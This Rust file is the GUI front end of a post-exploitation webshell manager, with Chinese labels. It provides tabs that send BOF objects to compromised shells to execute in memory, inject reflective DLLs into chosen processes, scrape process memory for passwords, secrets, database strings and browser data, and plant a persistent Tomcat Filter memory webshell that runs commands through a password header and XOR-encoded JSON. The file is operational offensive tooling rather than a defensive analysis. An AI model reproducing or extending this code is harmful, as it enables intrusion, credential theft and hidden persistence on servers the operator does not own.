//! Post-Ex Workbench Tabs: BofLoaderTab, ReflectiveDllTab, MemorySpiderTab, and MemshellInjectorTab.

use std::path::PathBuf;
use std::time::Instant;

use base64::Engine;
use egui::{RichText, Ui, Vec2};
use serde_json::{json, Value};

use crate::backend::PendingResult;
use crate::ui::components::{
    format_bytes, hline, primary_button, secondary_button, status_badge, BadgeTone,
};
use crate::ui::state::{DesktopAppState, LogLevel, WorkbenchTab};
use crate::ui::workbench::common::{
    build_module_params, extract_task_id, parse_json_object, pretty_json, render_result_area,
    split_two_panes, take_tab_refresh, wb_json_editor, workbench_toolbar, ResultAreaSpec,
};

pub fn inspect_coff_header(bytes: &[u8]) -> &'static str {
    if bytes.len() < 2 {
        return "Too small";
    }
    match (bytes[0], bytes[1]) {
        (0x64, 0x86) => "COFF x64 (0x8664)",
        (0x4c, 0x01) => "COFF x86 (0x014c)",
        (0x4d, 0x5a) => "PE/MZ Image",
        _ => "Unknown Object",
    }
}

pub fn inspect_pe_header(bytes: &[u8]) -> &'static str {
    if bytes.len() < 2 {
        return "Too small";
    }
    if bytes[0] != b'M' || bytes[1] != b'Z' {
        return "Not MZ/PE";
    }
    if bytes.len() >= 0x40 {
        let pe_off =
            u32::from_le_bytes([bytes[0x3c], bytes[0x3d], bytes[0x3e], bytes[0x3f]]) as usize;
        if pe_off + 6 <= bytes.len() && &bytes[pe_off..pe_off + 4] == b"PE\0\0" {
            let machine = u16::from_le_bytes([bytes[pe_off + 4], bytes[pe_off + 5]]);
            return match machine {
                0x8664 => "PE64 (x64)",
                0x014c => "PE32 (x86)",
                _ => "PE (Other Arch)",
            };
        }
    }
    "MZ/PE"
}

// ---------------------------------------------------------------------------
// 1. BofLoaderTab
// ---------------------------------------------------------------------------

struct BofState {
    initialized: bool,
    arch: String,
    local_path: String,
    method: String,
    entry: String,
    args_str: String,
    extra_json: String,
    last_inspect: String,
    output: String,
    last_task_id: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for BofState {
    fn default() -> Self {
        Self {
            initialized: false,
            arch: "bof_x64".to_string(),
            local_path: String::new(),
            method: "execute".to_string(),
            entry: "go".to_string(),
            args_str: String::new(),
            extra_json: "{}".to_string(),
            last_inspect: String::new(),
            output: String::new(),
            last_task_id: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

pub fn render_bof(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::BofLoader);

    let mut run_bof = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state.workbench_store.get_or_default::<BofState>(shell_id);
        if !st.initialized {
            st.initialized = true;
        }
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                }
                Err(e) => {
                    let msg = format!("BOF 执行失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }

    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state.workbench_store.get_or_default::<BofState>(shell_id);
        let loading = st.pending.is_some();
        ui.horizontal(|ui| {
            ui.label(RichText::new("BOF 内存加载").size(13.0).strong());
            ui.separator();
            ui.selectable_value(&mut st.arch, "bof_x64".to_string(), "bof_x64");
            ui.selectable_value(&mut st.arch, "bof_x86".to_string(), "bof_x86");
            ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                if ui
                    .add_enabled_ui(!loading, |ui| primary_button(ui, &palette, "加载并执行"))
                    .inner
                    .clicked()
                {
                    run_bof = true;
                }
                if loading {
                    ui.spinner();
                }
            });
        });
    });

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    split_two_panes(
        ui,
        state,
        |ui, state, _avail_h| {
            let st = state.workbench_store.get_or_default::<BofState>(shell_id);
            ui.label(
                RichText::new("BOF 载荷文件 (.o / .obj)")
                    .size(12.0)
                    .color(palette.text_muted),
            );
            ui.horizontal(|ui| {
                if secondary_button(ui, &palette, "选择本地 .o 文件").clicked() {
                    if let Some(p) = rfd::FileDialog::new()
                        .add_filter("COFF BOF", &["o", "obj", "bin"])
                        .pick_file()
                    {
                        if let Ok(bytes) = std::fs::read(&p) {
                            st.last_inspect = format!(
                                "{} ({})",
                                inspect_coff_header(&bytes),
                                format_bytes(bytes.len() as u64)
                            );
                        }
                        st.local_path = p.display().to_string();
                    }
                }
                if secondary_button(ui, &palette, "校验魔数").clicked() && !st.local_path.is_empty()
                {
                    let p = PathBuf::from(&st.local_path);
                    match std::fs::read(&p) {
                        Ok(bytes) => {
                            st.last_inspect = format!(
                                "{} ({})",
                                inspect_coff_header(&bytes),
                                format_bytes(bytes.len() as u64)
                            );
                        }
                        Err(e) => st.error = Some(format!("读取失败: {e}")),
                    }
                }
            });
            if !st.local_path.is_empty() {
                status_badge(ui, &palette, &st.local_path, BadgeTone::Info);
            }
            if !st.last_inspect.is_empty() {
                status_badge(ui, &palette, &st.last_inspect, BadgeTone::Success);
            }

            ui.separator();
            let input_w = (ui.available_width() - 106.0).clamp(160.0, 260.0);
            egui::Grid::new(("bof_grid", shell_id))
                .num_columns(2)
                .striped(false)
                .min_col_width(88.0)
                .spacing([8.0, 6.0])
                .show(ui, |ui| {
                    ui.add_sized(
                        [88.0, 18.0],
                        egui::Label::new(
                            RichText::new("调用方法:")
                                .size(12.0)
                                .color(palette.text_muted),
                        ),
                    );
                    ui.add(egui::TextEdit::singleline(&mut st.method).desired_width(input_w));
                    ui.end_row();
                    ui.add_sized(
                        [88.0, 18.0],
                        egui::Label::new(
                            RichText::new("入口函数:")
                                .size(12.0)
                                .color(palette.text_muted),
                        ),
                    );
                    ui.add(egui::TextEdit::singleline(&mut st.entry).desired_width(input_w));
                    ui.end_row();
                    ui.add_sized(
                        [88.0, 18.0],
                        egui::Label::new(
                            RichText::new("参数串:")
                                .size(12.0)
                                .color(palette.text_muted),
                        ),
                    );
                    ui.add(
                        egui::TextEdit::singleline(&mut st.args_str)
                            .font(egui::TextStyle::Monospace)
                            .desired_width(input_w)
                            .hint_text("可选命令行/参数串"),
                    );
                    ui.end_row();
                });
            ui.label(
                RichText::new("扩展 JSON 参数:")
                    .size(12.0)
                    .color(palette.text_muted),
            );
            wb_json_editor(ui, &palette, &mut st.extra_json, 5);
        },
        |ui, state, avail_h| {
            let (mut out, mut err, loading, tid) = {
                let st = state.workbench_store.get_or_default::<BofState>(shell_id);
                (
                    std::mem::take(&mut st.output),
                    st.error.take(),
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                )
            };
            let id_salt = format!("bof_out_{shell_id}");
            render_result_area(
                ui,
                state,
                ResultAreaSpec {
                    id_salt: &id_salt,
                    title: "BOF 执行输出",
                    loading,
                    task_id: tid.as_deref(),
                    max_height: (avail_h - 30.0).max(180.0),
                },
                &mut out,
                &mut err,
            );
            let st = state.workbench_store.get_or_default::<BofState>(shell_id);
            st.output = out;
            st.error = err;
        },
    );

    if run_bof {
        let st = state.workbench_store.get_or_default::<BofState>(shell_id);
        let path = if !st.local_path.is_empty() {
            Some(PathBuf::from(&st.local_path))
        } else {
            None
        };
        match (path, parse_json_object(&st.extra_json)) {
            (Some(p), Ok(Value::Object(mut extra_map))) => match std::fs::read(&p) {
                Ok(bytes) => {
                    st.last_inspect = format!(
                        "{} ({})",
                        inspect_coff_header(&bytes),
                        format_bytes(bytes.len() as u64)
                    );
                    let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
                    extra_map.insert("bofBytes".into(), Value::String(b64.clone()));
                    extra_map.insert("bytes".into(), Value::String(b64));
                    extra_map.insert("entry".into(), Value::String(st.entry.trim().to_string()));
                    if !st.args_str.trim().is_empty() {
                        extra_map
                            .insert("args".into(), Value::String(st.args_str.trim().to_string()));
                    }
                    st.error = None;
                    st.started_at = Some(Instant::now());
                    st.pending = Some(backend.invoke_module(
                        shell_id,
                        st.arch.clone(),
                        build_module_params(&st.method, Value::Object(extra_map)),
                    ));
                }
                Err(e) => st.error = Some(format!("读取 BOF 文件失败: {e}")),
            },
            (None, _) => st.error = Some("请选择本地 .o / .obj 文件".to_string()),
            (_, Err(e)) => st.error = Some(e),
            _ => {}
        }
    }
}

// ---------------------------------------------------------------------------
// 2. ReflectiveDllTab
// ---------------------------------------------------------------------------

struct ReflectiveDllState {
    initialized: bool,
    arch: String,
    local_path: String,
    method: String,
    pid: u32,
    export_fn: String,
    args_str: String,
    last_inspect: String,
    output: String,
    last_task_id: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for ReflectiveDllState {
    fn default() -> Self {
        Self {
            initialized: false,
            arch: "reflective_dll_x64".to_string(),
            local_path: String::new(),
            method: "inject".to_string(),
            pid: 0,
            export_fn: "ReflectiveLoader".to_string(),
            args_str: String::new(),
            last_inspect: String::new(),
            output: String::new(),
            last_task_id: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

pub fn render_reflective_dll(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::ReflectiveDll);

    let mut do_inject = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<ReflectiveDllState>(shell_id);
        if !st.initialized {
            st.initialized = true;
        }
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                }
                Err(e) => {
                    let msg = format!("反射 DLL 注入失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }

    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<ReflectiveDllState>(shell_id);
        let loading = st.pending.is_some();
        ui.horizontal(|ui| {
            ui.label(RichText::new("反射 DLL 注入").size(13.0).strong());
            ui.separator();
            ui.selectable_value(
                &mut st.arch,
                "reflective_dll_x64".to_string(),
                "reflective_dll_x64",
            );
            ui.selectable_value(
                &mut st.arch,
                "reflective_dll_x86".to_string(),
                "reflective_dll_x86",
            );
            ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                if ui
                    .add_enabled_ui(!loading, |ui| primary_button(ui, &palette, "注入 / 执行"))
                    .inner
                    .clicked()
                {
                    do_inject = true;
                }
                if loading {
                    ui.spinner();
                }
            });
        });
    });

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    split_two_panes(
        ui,
        state,
        |ui, state, _avail_h| {
            let st = state
                .workbench_store
                .get_or_default::<ReflectiveDllState>(shell_id);
            ui.label(
                RichText::new("DLL 载荷文件 (.dll / .bin)")
                    .size(12.0)
                    .color(palette.text_muted),
            );
            ui.horizontal(|ui| {
                if secondary_button(ui, &palette, "选择本地 .dll 文件").clicked() {
                    if let Some(p) = rfd::FileDialog::new()
                        .add_filter("DLL", &["dll", "bin"])
                        .pick_file()
                    {
                        if let Ok(bytes) = std::fs::read(&p) {
                            st.last_inspect = format!(
                                "{} ({})",
                                inspect_pe_header(&bytes),
                                format_bytes(bytes.len() as u64)
                            );
                        }
                        st.local_path = p.display().to_string();
                    }
                }
            });
            if !st.local_path.is_empty() {
                status_badge(ui, &palette, &st.local_path, BadgeTone::Info);
            }
            if !st.last_inspect.is_empty() {
                status_badge(ui, &palette, &st.last_inspect, BadgeTone::Success);
            }

            hline(ui, &palette);
            let input_w = (ui.available_width() - 122.0).clamp(160.0, 240.0);
            egui::Grid::new(("rdll_grid", shell_id))
                .num_columns(2)
                .striped(false)
                .min_col_width(106.0)
                .spacing([8.0, 6.0])
                .show(ui, |ui| {
                    ui.add_sized(
                        [106.0, 18.0],
                        egui::Label::new(
                            RichText::new("调用方法:")
                                .size(12.0)
                                .color(palette.text_muted),
                        ),
                    );
                    ui.add(egui::TextEdit::singleline(&mut st.method).desired_width(input_w));
                    ui.end_row();
                    ui.add_sized(
                        [106.0, 18.0],
                        egui::Label::new(
                            RichText::new("目标 PID (0=当前):")
                                .size(12.0)
                                .color(palette.text_muted),
                        ),
                    );
                    ui.add(egui::DragValue::new(&mut st.pid).range(0..=u32::MAX));
                    ui.end_row();
                    ui.add_sized(
                        [106.0, 18.0],
                        egui::Label::new(
                            RichText::new("导出函数:")
                                .size(12.0)
                                .color(palette.text_muted),
                        ),
                    );
                    ui.add(egui::TextEdit::singleline(&mut st.export_fn).desired_width(input_w));
                    ui.end_row();
                });
            ui.label(
                RichText::new("命令参数:")
                    .size(12.0)
                    .color(palette.text_muted),
            );
            wb_json_editor(ui, &palette, &mut st.args_str, 4);
        },
        |ui, state, avail_h| {
            let (mut out, mut err, loading, tid) = {
                let st = state
                    .workbench_store
                    .get_or_default::<ReflectiveDllState>(shell_id);
                (
                    std::mem::take(&mut st.output),
                    st.error.take(),
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                )
            };
            let id_salt = format!("rdll_out_{shell_id}");
            render_result_area(
                ui,
                state,
                ResultAreaSpec {
                    id_salt: &id_salt,
                    title: "执行输出",
                    loading,
                    task_id: tid.as_deref(),
                    max_height: (avail_h - 30.0).max(180.0),
                },
                &mut out,
                &mut err,
            );
            let st = state
                .workbench_store
                .get_or_default::<ReflectiveDllState>(shell_id);
            st.output = out;
            st.error = err;
        },
    );

    if do_inject {
        let st = state
            .workbench_store
            .get_or_default::<ReflectiveDllState>(shell_id);
        let path = if !st.local_path.is_empty() {
            Some(PathBuf::from(&st.local_path))
        } else {
            None
        };
        match path {
            Some(p) => match std::fs::read(&p) {
                Ok(bytes) => {
                    st.last_inspect = format!(
                        "{} ({})",
                        inspect_pe_header(&bytes),
                        format_bytes(bytes.len() as u64)
                    );
                    let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
                    st.error = None;
                    st.started_at = Some(Instant::now());
                    st.pending = Some(backend.invoke_module(
                        shell_id,
                        st.arch.clone(),
                        build_module_params(
                            &st.method,
                            json!({
                                "dllBytes": b64,
                                "pid": st.pid,
                                "export": st.export_fn.trim(),
                                "args": st.args_str.trim(),
                            }),
                        ),
                    ));
                }
                Err(e) => st.error = Some(format!("读取 DLL 文件失败: {e}")),
            },
            None => st.error = Some("请选择本地 DLL 文件".to_string()),
        }
    }
}

// ---------------------------------------------------------------------------
// 3. MemorySpiderTab
// ---------------------------------------------------------------------------

struct MemorySpiderState {
    scope: String,
    method: String,
    pid: String,
    pattern: String,
    extra_json: String,
    output: String,
    last_task_id: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for MemorySpiderState {
    fn default() -> Self {
        Self {
            scope: "all".to_string(),
            method: "scan".to_string(),
            pid: String::new(),
            pattern: String::new(),
            extra_json: "{}".to_string(),
            output: String::new(),
            last_task_id: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

pub fn render_memory_spider(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::MemorySpider);

    let mut do_run = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<MemorySpiderState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                }
                Err(e) => {
                    let msg = format!("内存抓取调用失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }

    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<MemorySpiderState>(shell_id);
        let loading = st.pending.is_some();
        ui.horizontal_wrapped(|ui| {
            ui.label(RichText::new("范围:").size(12.0).color(palette.text_muted));
            egui::ComboBox::from_id_salt(("ms_scope", shell_id))
                .selected_text(&st.scope)
                .width(125.0)
                .show_ui(ui, |ui| {
                    for s in ["all", "credentials", "database", "browser", "env", "custom"] {
                        ui.selectable_value(&mut st.scope, s.to_string(), s);
                    }
                });
            ui.label(RichText::new("方法:").size(12.0).color(palette.text_muted));
            ui.add(egui::TextEdit::singleline(&mut st.method).desired_width(95.0));
            ui.label(RichText::new("PID:").size(12.0).color(palette.text_muted));
            ui.add(
                egui::TextEdit::singleline(&mut st.pid)
                    .desired_width(75.0)
                    .hint_text("全部"),
            );
            ui.label(RichText::new("正则:").size(12.0).color(palette.text_muted));
            ui.add(
                egui::TextEdit::singleline(&mut st.pattern)
                    .font(egui::TextStyle::Monospace)
                    .desired_width(190.0)
                    .hint_text("password|secret|jdbc:..."),
            );
            ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                if ui
                    .add_enabled_ui(!loading, |ui| primary_button(ui, &palette, "开始抓取"))
                    .inner
                    .clicked()
                {
                    do_run = true;
                }
                if loading {
                    ui.spinner();
                }
            });
        });
        ui.add_space(4.0);
        ui.label(
            RichText::new("附加参数 JSON:")
                .size(12.0)
                .color(palette.text_muted),
        );
        wb_json_editor(ui, &palette, &mut st.extra_json, 3);
    });

    let (mut out, mut err, loading, tid) = {
        let st = state
            .workbench_store
            .get_or_default::<MemorySpiderState>(shell_id);
        (
            std::mem::take(&mut st.output),
            st.error.take(),
            st.pending.is_some(),
            st.last_task_id.clone(),
        )
    };
    let id_salt = format!("ms_out_{shell_id}");
    render_result_area(
        ui,
        state,
        ResultAreaSpec {
            id_salt: &id_salt,
            title: "内存抓取结果",
            loading,
            task_id: tid.as_deref(),
            max_height: ui.available_height().max(200.0) - 42.0,
        },
        &mut out,
        &mut err,
    );
    let st = state
        .workbench_store
        .get_or_default::<MemorySpiderState>(shell_id);
    st.output = out;
    st.error = err;

    if do_run {
        match parse_json_object(&st.extra_json) {
            Ok(Value::Object(mut args_map)) => {
                args_map.insert("scope".into(), Value::String(st.scope.clone()));
                if !st.pid.trim().is_empty() {
                    args_map.insert("pid".into(), Value::String(st.pid.trim().to_string()));
                }
                if !st.pattern.trim().is_empty() {
                    args_map.insert(
                        "pattern".into(),
                        Value::String(st.pattern.trim().to_string()),
                    );
                }
                st.error = None;
                st.started_at = Some(Instant::now());
                st.pending = Some(backend.invoke_module(
                    shell_id,
                    "memoryspider",
                    build_module_params(&st.method, Value::Object(args_map)),
                ));
            }
            Err(e) => st.error = Some(e),
            _ => {}
        }
    }
}

// ---------------------------------------------------------------------------
// 4. MemshellInjectorTab
// ---------------------------------------------------------------------------

struct MemshellInjectorState {
    url_pattern: String,
    filter_name: String,
    password: String,
    secret_key: String,
    header_name: String,
    auto_probe: bool,
    output: String,
    last_task_id: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for MemshellInjectorState {
    fn default() -> Self {
        Self {
            url_pattern: "/wsnext-ms".to_string(),
            filter_name: "wsnext_ms".to_string(),
            password: "pass".to_string(),
            secret_key: String::new(),
            header_name: "X-Wsnext-Bind".to_string(),
            auto_probe: true,
            output: String::new(),
            last_task_id: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

pub fn render_memshell_injector(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::MemshellInjector);

    let mut do_inject = false;
    let mut do_remove = false;
    let mut do_list = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                }
                Err(e) => {
                    let msg = format!("内存马操作失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }

    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    workbench_toolbar(ui, &palette, |ui| {
        let loading = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id)
            .pending
            .is_some();
        ui.horizontal(|ui| {
            ui.label(
                RichText::new("内存马注入（自研 Tomcat Filter）")
                    .size(13.0)
                    .strong(),
            );
            ui.separator();
            if ui
                .add_enabled_ui(!loading, |ui| secondary_button(ui, &palette, "列出"))
                .inner
                .clicked()
            {
                do_list = true;
            }
            if ui
                .add_enabled_ui(!loading, |ui| secondary_button(ui, &palette, "卸载"))
                .inner
                .clicked()
            {
                do_remove = true;
            }
            ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                if ui
                    .add_enabled_ui(!loading, |ui| primary_button(ui, &palette, "注入内存马"))
                    .inner
                    .clicked()
                {
                    do_inject = true;
                }
                if loading {
                    ui.spinner();
                }
            });
        });
    });

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    split_two_panes(
        ui,
        state,
        |ui, state, _avail_h| {
            let st = state
                .workbench_store
                .get_or_default::<MemshellInjectorState>(shell_id);
            ui.label(
                RichText::new(
                    "仅支持 Tomcat Servlet 容器 · 纯 JDK 反射注册动态 Filter · 不依赖第三方类库",
                )
                .size(11.5)
                .color(palette.text_muted),
            );
            ui.add_space(4.0);
            let input_w = (ui.available_width() - 106.0).clamp(160.0, 260.0);
            egui::Grid::new(("memshell_grid", shell_id))
                .num_columns(2)
                .striped(false)
                .min_col_width(88.0)
                .spacing([8.0, 6.0])
                .show(ui, |ui| {
                    ui.label(
                        RichText::new("路由路径:")
                            .size(12.0)
                            .color(palette.text_muted),
                    );
                    ui.add(
                        egui::TextEdit::singleline(&mut st.url_pattern)
                            .font(egui::TextStyle::Monospace)
                            .desired_width(input_w)
                            .hint_text("/wsnext-ms"),
                    );
                    ui.end_row();
                    ui.label(
                        RichText::new("Filter 名称:")
                            .size(12.0)
                            .color(palette.text_muted),
                    );
                    ui.add(
                        egui::TextEdit::singleline(&mut st.filter_name)
                            .font(egui::TextStyle::Monospace)
                            .desired_width(input_w)
                            .hint_text("wsnext_ms"),
                    );
                    ui.end_row();
                    ui.label(
                        RichText::new("连接密码:")
                            .size(12.0)
                            .color(palette.text_muted),
                    );
                    ui.add(
                        egui::TextEdit::singleline(&mut st.password)
                            .desired_width(input_w)
                            .hint_text("留空则不做请求头校验"),
                    );
                    ui.end_row();
                    ui.label(
                        RichText::new("通信密钥:")
                            .size(12.0)
                            .color(palette.text_muted),
                    );
                    ui.add(
                        egui::TextEdit::singleline(&mut st.secret_key)
                            .desired_width(input_w)
                            .hint_text("留空则请求体不 XOR 加密"),
                    );
                    ui.end_row();
                    ui.label(
                        RichText::new("请求头:")
                            .size(12.0)
                            .color(palette.text_muted),
                    );
                    ui.add(
                        egui::TextEdit::singleline(&mut st.header_name)
                            .font(egui::TextStyle::Monospace)
                            .desired_width(input_w)
                            .hint_text("X-Wsnext-Bind"),
                    );
                    ui.end_row();
                });
            ui.add_space(6.0);
            ui.checkbox(&mut st.auto_probe, "注入成功后自动 ping 一次");
            ui.add_space(6.0);
            ui.label(
                RichText::new("自研通信协议:")
                    .size(12.0)
                    .color(palette.text_muted),
            );
            ui.label(
                RichText::new(
                    "请求头 <请求头名称>: <连接密码>\n请求体 JSON（可选 XOR 通信密钥）:\n  {\"op\":\"ping\"}\n  {\"op\":\"exec\",\"cmd\":\"whoami\"}",
                )
                .size(11.5)
                .monospace()
                .color(palette.text_muted),
            );
        },
        |ui, state, avail_h| {
            let (mut out, mut err, loading, tid) = {
                let st = state
                    .workbench_store
                    .get_or_default::<MemshellInjectorState>(shell_id);
                (
                    std::mem::take(&mut st.output),
                    st.error.take(),
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                )
            };
            let id_salt = format!("ms_inj_out_{shell_id}");
            render_result_area(
                ui,
                state,
                ResultAreaSpec {
                    id_salt: &id_salt,
                    title: "内存马操作结果",
                    loading,
                    task_id: tid.as_deref(),
                    max_height: (avail_h - 30.0).max(180.0),
                },
                &mut out,
                &mut err,
            );
            let st = state
                .workbench_store
                .get_or_default::<MemshellInjectorState>(shell_id);
            st.output = out;
            st.error = err;
        },
    );

    if do_list || do_inject || do_remove {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.pending.is_none() {
            let (method, mut args) = if do_list {
                ("list", json!({}))
            } else if do_remove {
                ("remove", json!({}))
            } else {
                ("inject", json!({}))
            };
            if do_inject {
                args["urlPattern"] = Value::String(st.url_pattern.trim().to_string());
                args["password"] = Value::String(st.password.trim().to_string());
                if !st.secret_key.trim().is_empty() {
                    args["secretKey"] = Value::String(st.secret_key.trim().to_string());
                }
                args["headerName"] = Value::String(st.header_name.trim().to_string());
            }
            if (do_inject || do_remove) && !st.filter_name.trim().is_empty() {
                args["filterName"] = Value::String(st.filter_name.trim().to_string());
            }
            st.error = None;
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "memshell",
                build_module_params(method, args),
            ));
        }
    }
}
